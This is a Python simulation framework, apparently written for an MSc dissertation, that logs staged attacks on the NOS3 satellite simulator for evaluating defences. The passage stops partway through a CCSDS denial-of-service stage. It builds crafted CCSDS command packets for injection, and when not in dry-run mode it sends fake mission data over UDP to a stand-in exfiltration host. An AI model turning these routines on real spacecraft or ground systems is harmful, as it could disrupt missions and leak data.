#!/usr/bin/env python3
"""
Simulated Attack Event Framework for NOS3
==========================================

Provides a unified attack-orchestration layer that coordinates multi-stage
attack chains, generates STRIDE-classified event logs, simulates supply-chain
compromise, and produces evaluation-ready output for the dissertation.

Capabilities
------------
1. Multi-stage attack chains (reconnaissance → CCSDS injection → exfiltration)
2. Supply-chain compromise simulation (trojanised component behaviour)
3. STRIDE-classified + MITRE ATT&CK for ICS cross-referenced event logging
4. CCSDS Denial-of-Service (sequence exhaustion, flood) scenario
5. Telemetry injection scenario (craft and inject false TM packets)
6. Baseline vs. attack vs. mitigated comparison runs
7. Evaluation report generation (summary statistics, detection metrics)
8. Markdown table output for direct inclusion in the dissertation

CCSDS Protocol Note
-------------------
All CCSDS-based attack events build or reference CCSDS Space Packet Protocol
(CCSDS 133.0-B-2) formatted packets.  The event log records the APID, function
code, and packet hex for each injected command, enabling forensic trace.

CCSDS Packet Hex Format
-----------------------
Packets are encoded as a sequence of big-endian hex bytes:
  Byte 0–1: Primary header word 0 — version(3)|type(1)|sec-hdr(1)|APID(11)
             For APID=0x1880: 0x1880 | (1<<12) | (1<<11) = 0x1880 | 0x1800 = 0x1880
             But with version=0, type=1, sec-hdr=1: word0 = (0<<13)|(1<<12)|(1<<11)|(0x080) = 0x1880
  Byte 2–3: Primary header word 1 — seq-flags(2)|seq-count(14)
             Standalone (11) + count 0: (3<<14)|0 = 0xC000
  Byte 4–5: Data length = 2 (secondary header) - 1 = 1 → 0x0001
  Byte 6:   Function code (7 bits, MSB=0)
  Byte 7:   XOR checksum

Usage
-----
    python3 simulated-attack-event.py --demo                    # quick demo
    python3 simulated-attack-event.py --scenario full_chain     # all stages
    python3 simulated-attack-event.py --scenario supply_chain   # supply-chain only
    python3 simulated-attack-event.py --scenario ccsds_dos      # CCSDS DoS
    python3 simulated-attack-event.py --scenario tlm_inject     # TLM injection
    python3 simulated-attack-event.py --baseline                # capture baseline
    python3 simulated-attack-event.py --evaluate --scenario full_chain
    python3 simulated-attack-event.py --output-format markdown  # dissertation table
    python3 simulated-attack-event.py --config ../configs/nos3-config.yaml

Author : Shrivatsa Deshpande
Project: MSc Cyber Security – Cybersecurity Assessment of Small Satellites
"""

from __future__ import annotations

import argparse
import csv
import hashlib
import json
import logging
import os
import random
import socket
import struct
import sys
import time
try:
    import yaml
except ImportError:
    yaml = None
from dataclasses import asdict, dataclass, field
from datetime import datetime, timezone
from enum import Enum
from pathlib import Path
from typing import Optional

# Require Python 3.9+ for str.removesuffix
if sys.version_info < (3, 9):
    raise RuntimeError("Python 3.9 or later is required.")

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

LOG_FMT = "%(asctime)s | %(levelname)-8s | %(message)s"
LOG_DATE = "%Y-%m-%dT%H:%M:%S"


# ---------------------------------------------------------------------------
# CCSDS Packet Hex Builder
# ---------------------------------------------------------------------------

def _ccsds_cmd_hex(apid: int, function_code: int = 0, seq_count: int = 0) -> str:
    """
    Build a correct 8-byte CCSDS command packet hex string.

    Primary header (6 bytes):
      word0 = version(000)|type(1=cmd)|sec-hdr(1)|APID(11-bit)
      word1 = seq-flags(11=standalone)|seq-count(14-bit)
      word2 = data-length = secondary-header(2) - 1 = 1
    Secondary header (2 bytes):
      function_code (7-bit, MSB=0) | XOR checksum
    """
    word0 = (0 << 13) | (1 << 12) | (1 << 11) | (apid & 0x07FF)
    word1 = (3 << 14) | (seq_count & 0x3FFF)
    word2 = 1  # data_length = 2 sec-hdr bytes - 1

    # XOR checksum over primary header + function code
    blob = struct.pack(">HHH", word0, word1, word2) + struct.pack(">B", function_code & 0x7F)
    cs = 0xFF
    for b in blob:
        cs ^= b

    raw = struct.pack(">HHH", word0, word1, word2) + struct.pack(">BB", function_code & 0x7F, cs)
    return " ".join(f"{b:02X}" for b in raw)


def _ccsds_tlm_hex(apid: int, seq_count: int = 1, payload_len: int = 8) -> str:
    """
    Build a correct CCSDS telemetry packet hex string.

    Telemetry packets use packet type = 0 (source = spacecraft).
    word0 = version(000)|type(0=tlm)|sec-hdr(1)|APID(11-bit)
    word1 = seq-flags(11)|seq-count
    word2 = data_length = (secondary_hdr + payload_bytes) - 1
    The secondary header is 6 bytes (CCSDS time code) for telemetry.
    """
    SEC_HDR_LEN = 6  # 6-byte secondary header (CCSDS time code, TLM convention)
    word0 = (0 << 13) | (0 << 12) | (1 << 11) | (apid & 0x07FF)
    word1 = (3 << 14) | (seq_count & 0x3FFF)
    word2 = SEC_HDR_LEN + payload_len - 1

    raw = struct.pack(">HHH", word0, word1, word2) + bytes(SEC_HDR_LEN + payload_len)
    return " ".join(f"{b:02X}" for b in raw)


# ---------------------------------------------------------------------------
# STRIDE Classification
# ---------------------------------------------------------------------------

class STRIDECategory(str, Enum):
    SPOOFING               = "Spoofing"
    TAMPERING              = "Tampering"
    REPUDIATION            = "Repudiation"
    INFORMATION_DISCLOSURE = "Information Disclosure"
    DENIAL_OF_SERVICE      = "Denial of Service"
    ELEVATION_OF_PRIVILEGE = "Elevation of Privilege"


class AttackPhase(str, Enum):
    RECONNAISSANCE = "reconnaissance"
    INITIAL_ACCESS = "initial_access"
    EXECUTION      = "execution"
    PERSISTENCE    = "persistence"
    EXFILTRATION   = "exfiltration"
    IMPACT         = "impact"


class Severity(str, Enum):
    LOW      = "low"
    MEDIUM   = "medium"
    HIGH     = "high"
    CRITICAL = "critical"


class AdversaryModel(str, Enum):
    """High-level adversary category for threat modelling chapter."""
    NATION_STATE  = "nation_state"
    INSIDER       = "insider"
    OPPORTUNIST   = "opportunist"
    SUPPLY_CHAIN  = "supply_chain_actor"


# ---------------------------------------------------------------------------
# MITRE ATT&CK for ICS Mapping
# ---------------------------------------------------------------------------

# Subset of MITRE ATT&CK for ICS (v14) techniques relevant to space systems.
# Cross-referencing STRIDE events with ATT&CK enables alignment with industry
# threat intelligence frameworks.
MITRE_ATTACK_ICS = {
    # Technique ID: (Tactic, Technique Name)
    "T0856": ("Collection",         "Spoof Reporting Message"),
    "T0815": ("Inhibit Response",   "Denial of View"),
    "T0814": ("Inhibit Response",   "Denial of Service"),
    "T0836": ("Impair Process",     "Modify Parameter"),
    "T0855": ("Inhibit Response",   "Unauthorized Command Message"),
    "T0802": ("Initial Access",     "Exploit Public-Facing Application"),
    "T0862": ("Lateral Movement",   "Supply Chain Compromise"),
    "T0830": ("Initial Access",     "Adversary-in-the-Middle"),
    "T0840": ("Evasion",            "Network Connection Enumeration"),
    "T0858": ("Persistence",        "Change Credential"),
}

# Maps STRIDE categories to likely ATT&CK for ICS technique IDs
STRIDE_TO_ATTACK: dict[str, list[str]] = {
    STRIDECategory.SPOOFING.value:               ["T0856", "T0830"],
    STRIDECategory.TAMPERING.value:              ["T0836", "T0856"],
    STRIDECategory.REPUDIATION.value:            ["T0856", "T0815"],
    STRIDECategory.INFORMATION_DISCLOSURE.value: ["T0840", "T0862"],
    STRIDECategory.DENIAL_OF_SERVICE.value:      ["T0814", "T0815"],
    STRIDECategory.ELEVATION_OF_PRIVILEGE.value: ["T0855", "T0836"],
}


def get_attack_techniques(stride_categories: list[str]) -> list[dict]:
    """Return MITRE ATT&CK for ICS technique records for given STRIDE categories."""
    seen: set[str] = set()
    techniques = []
    for cat in stride_categories:
        for tid in STRIDE_TO_ATTACK.get(cat, []):
            if tid not in seen and tid in MITRE_ATTACK_ICS:
                seen.add(tid)
                tactic, name = MITRE_ATTACK_ICS[tid]
                techniques.append({"id": tid, "tactic": tactic, "technique": name})
    return techniques


# ---------------------------------------------------------------------------
# Data classes
# ---------------------------------------------------------------------------

@dataclass
class AttackEvent:
    """A single structured attack event with STRIDE and ATT&CK classification."""

    timestamp: str
    event_id: str
    phase: str
    attack_vector: str
    stride_categories: list[str]
    attack_techniques: list[dict]   # MITRE ATT&CK for ICS technique records
    severity: str
    target_subsystem: str
    description: str
    ccsds_apid: Optional[int]       # CCSDS APID if a packet-level event
    ccsds_packet_hex: str           # hex dump of the relevant CCSDS packet
    observable_indicators: list[str]
    success: bool
    adversary_model: str = AdversaryModel.NATION_STATE.value  # threat model category
    detected: bool = False
    detection_method: str = ""
    detection_latency_ms: float = 0.0
    mission_impact: str = ""
    notes: str = ""

    def to_dict(self) -> dict:
        return asdict(self)


@dataclass
class BaselineMetrics:
    """Captured baseline behaviour metrics for comparison."""

    capture_start: str
    capture_end: str
    duration_s: float
    telemetry_count: int
    telemetry_rate_hz: float
    command_count: int
    command_success_rate: float
    avg_response_time_ms: float
    subsystem_state_changes: int
    anomalies_detected: int

    def to_dict(self) -> dict:
        return asdict(self)


@dataclass
class EvaluationResult:
    """Comparison of baseline vs. attack vs. mitigated runs."""

    scenario: str
    baseline_tlm_rate: float
    attack_tlm_rate: float
    mitigated_tlm_rate: float
    attack_detection_rate: float
    false_positive_rate: float
    avg_detection_latency_ms: float
    mission_impact_score: float      # 0.0 (none) to 1.0 (total mission loss)
    mitigation_overhead_pct: float
    risk_reduction_pct: float

    def to_dict(self) -> dict:
        return asdict(self)


# ---------------------------------------------------------------------------
# Event Logger
# ---------------------------------------------------------------------------

class EventLogger:
    """Writes structured attack-event logs in JSONL, CSV, or Markdown format."""

    def __init__(self, log_dir: Path, run_id: str, fmt: str = "jsonl"):
        self.log_dir = log_dir
        self.log_dir.mkdir(parents=True, exist_ok=True)
        self.run_id = run_id
        self.fmt = fmt
        self.events: list[AttackEvent] = []

        if fmt == "markdown":
            ext = "md"
        elif fmt == "csv":
            ext = "csv"
        else:
            ext = "jsonl"

        self.log_path = self.log_dir / f"attack_events_{run_id}.{ext}"
        self._fh = open(self.log_path, "w", encoding="utf-8", newline="")

        if fmt == "csv":
            self._csv_writer = csv.writer(self._fh)
            self._csv_writer.writerow([
                "timestamp", "event_id", "phase", "attack_vector",
                "stride_categories", "attack_techniques", "severity", "target_subsystem",
                "description", "ccsds_apid", "adversary_model", "success",
                "detected", "detection_method", "detection_latency_ms", "mission_impact",
            ])
        elif fmt == "markdown":
            self._fh.write("# Attack Event Log\n\n")
            self._fh.write(
                "| Event ID | Phase | Attack Vector | STRIDE | Severity | "
                "Target | Adversary | Detected | Mission Impact |\n"
            )
            self._fh.write(
                "|----------|-------|---------------|--------|----------|"
                "--------|-----------|----------|----------------|\n"
            )

    def record(self, event: AttackEvent) -> None:
        self.events.append(event)
        if self.fmt == "jsonl":
            self._fh.write(json.dumps(event.to_dict()) + "\n")
        elif self.fmt == "csv":
            self._csv_writer.writerow([
                event.timestamp, event.event_id, event.phase,
                event.attack_vector, "|".join(event.stride_categories),
                "|".join(t["id"] for t in event.attack_techniques),
                event.severity, event.target_subsystem, event.description,
                event.ccsds_apid or "n/a", event.adversary_model, event.success,
                event.detected, event.detection_method,
                event.detection_latency_ms, event.mission_impact,
            ])
        elif self.fmt == "markdown":
            stride_str = ", ".join(event.stride_categories)
            detected_str = f"✓ ({event.detection_method})" if event.detected else "✗"
            self._fh.write(
                f"| {event.event_id} | {event.phase} | {event.attack_vector} "
                f"| {stride_str} | {event.severity} | {event.target_subsystem} "
                f"| {event.adversary_model} | {detected_str} "
                f"| {event.mission_impact or '—'} |\n"
            )
        self._fh.flush()

    def summary(self) -> dict:
        total = len(self.events)
        successful = sum(1 for e in self.events if e.success)
        detected = sum(1 for e in self.events if e.detected)
        by_phase: dict[str, int] = {}
        by_severity: dict[str, int] = {}
        by_stride: dict[str, int] = {}
        by_adversary: dict[str, int] = {}
        for e in self.events:
            by_phase[e.phase] = by_phase.get(e.phase, 0) + 1
            by_severity[e.severity] = by_severity.get(e.severity, 0) + 1
            by_adversary[e.adversary_model] = by_adversary.get(e.adversary_model, 0) + 1
            for s in e.stride_categories:
                by_stride[s] = by_stride.get(s, 0) + 1

        return {
            "run_id": self.run_id,
            "total_events": total,
            "successful_attacks": successful,
            "detected_attacks": detected,
            "detection_rate_pct": round(100 * detected / max(total, 1), 2),
            "success_rate_pct": round(100 * successful / max(total, 1), 2),
            "by_phase": by_phase,
            "by_severity": by_severity,
            "by_stride_category": by_stride,
            "by_adversary_model": by_adversary,
        }

    def close(self) -> None:
        summary = self.summary()
        if self.fmt == "jsonl":
            self._fh.write(json.dumps({"_summary": summary}) + "\n")
        elif self.fmt == "markdown":
            self._fh.write("\n## Summary\n\n")
            self._fh.write(f"- **Total events**: {summary['total_events']}\n")
            self._fh.write(f"- **Successful attacks**: {summary['successful_attacks']}\n")
            self._fh.write(f"- **Detected**: {summary['detected_attacks']} "
                           f"({summary['detection_rate_pct']}%)\n\n")
            self._fh.write("### STRIDE Breakdown\n\n| Category | Count |\n|----------|-------|\n")
            for cat, cnt in sorted(summary["by_stride_category"].items()):
                self._fh.write(f"| {cat} | {cnt} |\n")
            self._fh.write("\n### Adversary Model Distribution\n\n| Model | Count |\n|-------|-------|\n")
            for model, cnt in sorted(summary["by_adversary_model"].items()):
                self._fh.write(f"| {model} | {cnt} |\n")
        self._fh.close()
        logging.info("Event log written to %s", self.log_path)
        logging.info("Summary: %s", json.dumps(summary, indent=2))


# ---------------------------------------------------------------------------
# Supply-Chain Compromise Simulation
# ---------------------------------------------------------------------------

class SupplyChainCompromise:
    """
    Simulates a trojanised software component that passes initial checks
    but activates malicious behaviour after a trigger delay.
    """

    def __init__(
        self,
        component_name: str = "sample_sensor_driver",
        trigger_delay_s: float = 10.0,
        exfil_interval_s: float = 5.0,
        exfil_host: str = "10.0.0.99",
        exfil_port: int = 9999,
        dry_run: bool = True,
    ):
        self.component_name = component_name
        self.trigger_delay = trigger_delay_s
        self.exfil_interval = exfil_interval_s
        self.exfil_host = exfil_host
        self.exfil_port = exfil_port
        self.dry_run = dry_run
        self._activated = False
        self._event_counter = 0

    def _next_id(self) -> str:
        self._event_counter += 1
        return f"SC-{self._event_counter:04d}"

    def integrity_check_pass(self) -> AttackEvent:
        """Simulate the trojan passing initial integrity checks."""
        cats = [STRIDECategory.TAMPERING.value]
        return AttackEvent(
            timestamp=datetime.now(timezone.utc).isoformat() + "Z",
            event_id=self._next_id(),
            phase=AttackPhase.INITIAL_ACCESS.value,
            attack_vector="supply_chain_trojan",
            stride_categories=cats,
            attack_techniques=get_attack_techniques(cats),
            severity=Severity.LOW.value,
            target_subsystem="software_integration",
            description=f"Trojanised component '{self.component_name}' passes integrity verification",
            ccsds_apid=None,
            ccsds_packet_hex="",
            observable_indicators=["checksum_match", "signature_valid"],
            success=True,
            adversary_model=AdversaryModel.SUPPLY_CHAIN.value,
            notes="Trojan dormant; no observable malicious behaviour yet",
        )

    def dormant_phase(self, duration_s: float) -> list[AttackEvent]:
        """Simulate the trojan remaining dormant while appearing normal."""
        events = []
        cats = [STRIDECategory.TAMPERING.value]
        steps = max(1, int(duration_s / 2))
        for i in range(steps):
            events.append(AttackEvent(
                timestamp=datetime.now(timezone.utc).isoformat() + "Z",
                event_id=self._next_id(),
                phase=AttackPhase.PERSISTENCE.value,
                attack_vector="supply_chain_trojan",
                stride_categories=cats,
                attack_techniques=get_attack_techniques(cats),
                severity=Severity.LOW.value,
                target_subsystem=self.component_name,
                description=f"Trojan dormant — normal operation (step {i+1}/{steps})",
                ccsds_apid=None,
                ccsds_packet_hex="",
                observable_indicators=["normal_telemetry", "expected_state_transitions"],
                success=True,
                adversary_model=AdversaryModel.SUPPLY_CHAIN.value,
                notes=f"Waiting for trigger delay ({self.trigger_delay}s)",
            ))
            time.sleep(min(2.0, duration_s / steps))
        return events

    def activate(self) -> AttackEvent:
        """Trigger the trojan's malicious payload."""
        self._activated = True
        cats = [STRIDECategory.TAMPERING.value, STRIDECategory.ELEVATION_OF_PRIVILEGE.value]
        return AttackEvent(
            timestamp=datetime.now(timezone.utc).isoformat() + "Z",
            event_id=self._next_id(),
            phase=AttackPhase.EXECUTION.value,
            attack_vector="supply_chain_trojan",
            stride_categories=cats,
            attack_techniques=get_attack_techniques(cats),
            severity=Severity.CRITICAL.value,
            target_subsystem=self.component_name,
            description="Trojan payload activated — malicious routines now executing",
            ccsds_apid=None,
            ccsds_packet_hex="",
            observable_indicators=[
                "unexpected_memory_access",
                "anomalous_cpu_spike",
                "new_network_connection_attempt",
            ],
            success=True,
            adversary_model=AdversaryModel.SUPPLY_CHAIN.value,
            mission_impact="Potential full compromise of flight software integrity",
        )

    def exfiltrate_data(self) -> AttackEvent:
        """Simulate data exfiltration to an external host."""
        import hashlib as _hl
        fake_data = {
            "mission_state": random.choice(["NOMINAL", "SAFE_MODE", "SCIENCE"]),
            "battery_v": round(random.uniform(7.0, 8.4), 2),
            "position_lat": round(random.uniform(-90, 90), 4),
            "position_lon": round(random.uniform(-180, 180), 4),
            "crypto_keys_hash": _hl.sha256(os.urandom(32)).hexdigest()[:16],
        }

        if not self.dry_run:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                sock.sendto(json.dumps(fake_data).encode(), (self.exfil_host, self.exfil_port))
                sock.close()
            except OSError:
                pass

        cats = [STRIDECategory.INFORMATION_DISCLOSURE.value]
        return AttackEvent(
            timestamp=datetime.now(timezone.utc).isoformat() + "Z",
            event_id=self._next_id(),
            phase=AttackPhase.EXFILTRATION.value,
            attack_vector="supply_chain_trojan",
            stride_categories=cats,
            attack_techniques=get_attack_techniques(cats),
            severity=Severity.HIGH.value,
            target_subsystem="telemetry_store",
            description=f"Exfiltrating mission data to {self.exfil_host}:{self.exfil_port}",
            ccsds_apid=None,
            ccsds_packet_hex="",
            observable_indicators=[
                "outbound_udp_to_unknown_host",
                "data_volume_anomaly",
            ],
            success=True,
            adversary_model=AdversaryModel.SUPPLY_CHAIN.value,
            mission_impact="Sensitive mission data exposed to adversary",
            notes=f"Exfiltrated keys: {list(fake_data.keys())}",
        )

    def sabotage_telemetry(self) -> AttackEvent:
        """Simulate subtle telemetry manipulation."""
        cats = [STRIDECategory.TAMPERING.value, STRIDECategory.REPUDIATION.value]
        return AttackEvent(
            timestamp=datetime.now(timezone.utc).isoformat() + "Z",
            event_id=self._next_id(),
            phase=AttackPhase.IMPACT.value,
            attack_vector="supply_chain_trojan",
            stride_categories=cats,
            attack_techniques=get_attack_techniques(cats),
            severity=Severity.HIGH.value,
            target_subsystem="telemetry_generation",
            description="Trojan subtly modifying outbound telemetry values",
            ccsds_apid=None,
            ccsds_packet_hex="",
            observable_indicators=[
                "telemetry_drift_from_expected",
                "checksum_mismatch_on_ground",
            ],
            success=True,
            adversary_model=AdversaryModel.SUPPLY_CHAIN.value,
            mission_impact="Ground operators receive misleading spacecraft state data",
        )


# ---------------------------------------------------------------------------
# Attack Chain Orchestrator
# ---------------------------------------------------------------------------

class AttackChainOrchestrator:
    """Coordinates multi-stage attack scenarios."""

    def __init__(self, logger: EventLogger, dry_run: bool = True,
                 cfg: Optional[dict] = None, mitigations: Optional[dict] = None):
        self.logger = logger
        self.dry_run = dry_run
        self.cfg = cfg or {}
        self.mitigations = mitigations or {}
        self._event_counter = 0

        # Mitigation flags for auto-detection simulation
        cmd_auth = self.mitigations.get("command_authentication", {})
        self.cmd_auth_enabled = cmd_auth.get("enabled", False)
        anomaly = self.mitigations.get("anomaly_detection", {})
        self.anomaly_enabled = anomaly.get("enabled", False)
        self.tlm_integrity = self.mitigations.get("telemetry_integrity", {}).get("enabled", False)

    def _next_id(self, prefix: str = "EV") -> str:
        self._event_counter += 1
        return f"{prefix}-{self._event_counter:04d}"

    def _apply_mitigations(self, event: AttackEvent) -> AttackEvent:
        """
        Simulate whether active mitigations would detect this event.
        Sets event.detected and event.detection_method based on YAML flags.
        """
        if not (self.cmd_auth_enabled or self.anomaly_enabled or self.tlm_integrity):
            return event

        vector = event.attack_vector
        if self.cmd_auth_enabled and vector in ("telecommand_injection", "ccsds_dos"):
            if STRIDECategory.SPOOFING.value in event.stride_categories or \
               STRIDECategory.ELEVATION_OF_PRIVILEGE.value in event.stride_categories:
                event.detected = True
                event.detection_method = "command_authentication_hmac"
                event.detection_latency_ms = round(random.uniform(5, 50), 1)

        if self.anomaly_enabled and vector == "gps_spoofing":
            if STRIDECategory.SPOOFING.value in event.stride_categories:
                event.detected = True
                event.detection_method = "anomaly_detection_position_delta"
                event.detection_latency_ms = round(random.uniform(100, 500), 1)

        if self.tlm_integrity and vector == "telemetry_injection":
            event.detected = True
            event.detection_method = "telemetry_integrity_hash"
            event.detection_latency_ms = round(random.uniform(10, 100), 1)

        return event

    # ---- Reconnaissance ----

    def reconnaissance(self) -> list[AttackEvent]:
        """Simulate attacker reconnaissance of the satellite system."""
        logging.info("--- Phase: Reconnaissance ---")
        events = []

        recon_actions = [
            ("Port scan of ground-segment services", "ground_station",
             [STRIDECategory.INFORMATION_DISCLOSURE.value], Severity.LOW.value,
             ["network_scan_traffic", "connection_attempts_to_closed_ports"],
             AdversaryModel.NATION_STATE.value),
            ("RF signal analysis to identify uplink frequency", "communication_link",
             [STRIDECategory.INFORMATION_DISCLOSURE.value], Severity.MEDIUM.value,
             ["rf_monitoring_near_ground_station"],
             AdversaryModel.NATION_STATE.value),
            ("OSINT on mission parameters and command protocols", "mission_ops",
             [STRIDECategory.INFORMATION_DISCLOSURE.value], Severity.LOW.value,
             ["none_observable"],
             AdversaryModel.OPPORTUNIST.value),
            ("Identify CCSDS packet structure through traffic analysis", "command_interface",
             [STRIDECategory.INFORMATION_DISCLOSURE.value], Severity.MEDIUM.value,
             ["unusual_traffic_pattern_analysis"],
             AdversaryModel.NATION_STATE.value),
        ]

        for desc, target, stride, sev, indicators, adversary in recon_actions:
            event = AttackEvent(
                timestamp=datetime.now(timezone.utc).isoformat() + "Z",
                event_id=self._next_id("RECON"),
                phase=AttackPhase.RECONNAISSANCE.value,
                attack_vector="reconnaissance",
                stride_categories=stride,
                attack_techniques=get_attack_techniques(stride),
                severity=sev,
                target_subsystem=target,
                description=desc,
                ccsds_apid=None,
                ccsds_packet_hex="",
                observable_indicators=indicators,
                success=True,
                adversary_model=adversary,
            )
            event = self._apply_mitigations(event)
            events.append(event)
            self.logger.record(event)
            time.sleep(0.5)

        return events

    # ---- Command Injection Chain ----

    def command_injection_chain(self) -> list[AttackEvent]:
        """Multi-stage command injection: recon → craft → inject → escalate."""
        logging.info("--- Phase: Command Injection Chain ---")
        events = []

        # APID definitions per cFS defaults
        APID_CI_NOOP    = 0x1880
        APID_MODE_CHG   = 0x1882
        APID_ES_RESET   = 0x1806

        stages = [
            {
                "phase": AttackPhase.INITIAL_ACCESS.value,
                "desc": "Craft CCSDS no-op command packet to test command acceptance",
                "target": "command_ingest",
                "stride": [STRIDECategory.SPOOFING.value],
                "severity": Severity.MEDIUM.value,
                "indicators": ["unexpected_noop_in_cmd_log"],
                "impact": "Confirms unauthenticated command acceptance",
                "apid": APID_CI_NOOP, "fc": 0,
                "adversary": AdversaryModel.NATION_STATE.value,
            },
            {
                "phase": AttackPhase.EXECUTION.value,
                "desc": "Inject mode-change command to alter spacecraft operational state",
                "target": "flight_software",
                "stride": [STRIDECategory.SPOOFING.value, STRIDECategory.ELEVATION_OF_PRIVILEGE.value],
                "severity": Severity.HIGH.value,
                "indicators": ["unauthorised_mode_transition", "state_change_without_operator_cmd"],
                "impact": "Spacecraft enters unintended operational mode",
                "apid": APID_MODE_CHG, "fc": 3,
                "adversary": AdversaryModel.NATION_STATE.value,
            },
            {
                "phase": AttackPhase.IMPACT.value,
                "desc": "Inject processor-reset command to disrupt mission operations",
                "target": "executive_services",
                "stride": [STRIDECategory.DENIAL_OF_SERVICE.value, STRIDECategory.ELEVATION_OF_PRIVILEGE.value],
                "severity": Severity.CRITICAL.value,
                "indicators": ["unexpected_reboot_event", "telemetry_gap"],
                "impact": "Mission interrupted; potential data loss during reset",
                "apid": APID_ES_RESET, "fc": 2,
                "adversary": AdversaryModel.NATION_STATE.value,
            },
        ]

        for stage in stages:
            pkt_hex = _ccsds_cmd_hex(stage["apid"], stage["fc"])
            event = AttackEvent(
                timestamp=datetime.now(timezone.utc).isoformat() + "Z",
                event_id=self._next_id("CMD"),
                phase=stage["phase"],
                attack_vector="telecommand_injection",
                stride_categories=stage["stride"],
                attack_techniques=get_attack_techniques(stage["stride"]),
                severity=stage["severity"],
                target_subsystem=stage["target"],
                description=stage["desc"],
                ccsds_apid=stage["apid"],
                ccsds_packet_hex=pkt_hex,
                observable_indicators=stage["indicators"],
                success=True,
                adversary_model=stage["adversary"],
                mission_impact=stage["impact"],
            )
            event = self._apply_mitigations(event)
            events.append(event)
            self.logger.record(event)
            time.sleep(1.0)

        return events

    # ---- GPS Spoofing Chain ----

    def gps_spoofing_chain(self) -> list[AttackEvent]:
        """Simulate a GPS spoofing progression."""
        logging.info("--- Phase: GPS Spoofing Chain ---")
        events = []

        stages = [
            {
                "phase": AttackPhase.INITIAL_ACCESS.value,
                "desc": "Begin gradual GPS position drift (0.00001°/s)",
                "target": "gps_receiver",
                "stride": [STRIDECategory.SPOOFING.value, STRIDECategory.TAMPERING.value],
                "severity": Severity.MEDIUM.value,
                "indicators": ["subtle_position_drift", "navigation_filter_residual_increase"],
                "impact": "Slight degradation in position accuracy",
                "adversary": AdversaryModel.NATION_STATE.value,
            },
            {
                "phase": AttackPhase.EXECUTION.value,
                "desc": "Accelerate drift rate to induce significant navigation error",
                "target": "gps_receiver",
                "stride": [STRIDECategory.SPOOFING.value, STRIDECategory.TAMPERING.value],
                "severity": Severity.HIGH.value,
                "indicators": ["position_jump_exceeds_threshold", "velocity_discontinuity"],
                "impact": "Attitude control may respond to incorrect position data",
                "adversary": AdversaryModel.NATION_STATE.value,
            },
            {
                "phase": AttackPhase.IMPACT.value,
                "desc": "Inject time spoofing to desynchronise onboard clock",
                "target": "timing_subsystem",
                "stride": [STRIDECategory.SPOOFING.value, STRIDECategory.DENIAL_OF_SERVICE.value],
                "severity": Severity.CRITICAL.value,
                "indicators": ["time_offset_exceeds_tolerance", "scheduler_timing_anomaly"],
                "impact": "Subsystem scheduling errors; potential telemetry timestamp corruption",
                "adversary": AdversaryModel.NATION_STATE.value,
            },
        ]

        for stage in stages:
            event = AttackEvent(
                timestamp=datetime.now(timezone.utc).isoformat() + "Z",
                event_id=self._next_id("GPS"),
                phase=stage["phase"],
                attack_vector="gps_spoofing",
                stride_categories=stage["stride"],
                attack_techniques=get_attack_techniques(stage["stride"]),
                severity=stage["severity"],
                target_subsystem=stage["target"],
                description=stage["desc"],
                ccsds_apid=None,
                ccsds_packet_hex="",
                observable_indicators=stage["indicators"],
                success=True,
                adversary_model=stage["adversary"],
                mission_impact=stage["impact"],
            )
            event = self._apply_mitigations(event)
            events.append(event)
            self.logger.record(event)
            time.sleep(1.0)

        return events

    # ---- Supply-Chain Attack ----

    def supply_chain_attack(self) -> list[AttackEvent]:
        """Run the full supply-chain compromise simulation."""
        logging.info("--- Phase: Supply-Chain Compromise ---")

        sc_cfg = self.cfg.get("attack_events", {}).get("supply_chain", {})
        trojan = SupplyChainCompromise(
            trigger_delay_s=sc_cfg.get("trojan_trigger_delay_s", 5.0),
            exfil_interval_s=sc_cfg.get("exfil_interval_s", 3.0),
            exfil_host=sc_cfg.get("exfil_target_host", "10.0.0.99"),
            exfil_port=sc_cfg.get("exfil_target_port", 9999),
            dry_run=self.dry_run,
        )

        events = []

        # Pass integrity check
        ev = trojan.integrity_check_pass()
        events.append(ev)
        self.logger.record(ev)

        # Dormant phase (shortened for demo)
        dormant = trojan.dormant_phase(min(trojan.trigger_delay, 6.0))
        for ev in dormant:
            events.append(ev)
            self.logger.record(ev)

        # Activate
        ev = trojan.activate()
        events.append(ev)
        self.logger.record(ev)

        # Exfiltrate x3
        for _ in range(3):
            ev = trojan.exfiltrate_data()
            events.append(ev)
            self.logger.record(ev)
            time.sleep(1.0)

        # Sabotage telemetry
        ev = trojan.sabotage_telemetry()
        events.append(ev)
        self.logger.record(ev)

        return events

    def ccsds_dos_chain(self) -> list[AttackEvent]:
        """
        CCSDS Denial-of-Service attack chain:
        1. APID reconnaissance — sweep APID space to find live applications
        2. Sequence exhaustion — cycle all 14-bit CCSDS sequence counts for target APID
        3. Flood attack — saturate cFS command pipeline with max-rate CCSDS packets
        """
        logging.info("--- Phase: CCSDS Denial-of-Service Chain ---")
        events = []

        # Sequence exhaustion packet with maximum 14-bit sequence count (0x3FFF):
        # Primary header word1 = seq-flags(11) | seq-count(14) = (3<<14)|0x3FFF = 0xFFFF
        # word0 for APID=0x1880: (0<<13)|(1<<12)|(1<<11)|0x080 = 0x1880
        # Full packet hex: 18 80 FF FF 00 01 00 <checksum>
        seq_max_hex = _ccsds_cmd_hex(0x1880, 0, 0x3FFF)   # fc=0, seq=max

        stages = [
            {
                "phase": AttackPhase.RECONNAISSANCE.value,
                "desc": "CCSDS APID scan: probe APID range 0x1800–0x19FF to identify live cFS applications",
                "target": "command_ingest",
                "stride": [STRIDECategory.INFORMATION_DISCLOSURE.value],
                "severity": Severity.LOW.value,
                "indicators": ["high_rate_noop_commands", "apid_range_probing"],
                "impact": "Identifies active flight software applications for targeting",
                "apid": 0x1800,
                "pkt_hex": _ccsds_cmd_hex(0x1800, 0, 0),
                "adversary": AdversaryModel.NATION_STATE.value,
            },
            {
                "phase": AttackPhase.EXECUTION.value,
                "desc": "CCSDS sequence-count exhaustion: cycle 14-bit counter to cause rollover DoS",
                "target": "command_ingest",
                "stride": [STRIDECategory.DENIAL_OF_SERVICE.value],
                "severity": Severity.MEDIUM.value,
                "indicators": ["sequence_counter_rollover", "rapid_sequence_increment"],
                "impact": "CCSDS sequence gap detection may misclassify replayed packets as fresh",
                "apid": 0x1880,
                "pkt_hex": seq_max_hex,   # correct hex for APID=0x1880, seq_count=0x3FFF
                "adversary": AdversaryModel.NATION_STATE.value,
            },
            {
                "phase": AttackPhase.IMPACT.value,
                "desc": "CCSDS flood: saturate cFS CI_LAB UDP port with max-rate command packets",
                "target": "command_ingest",
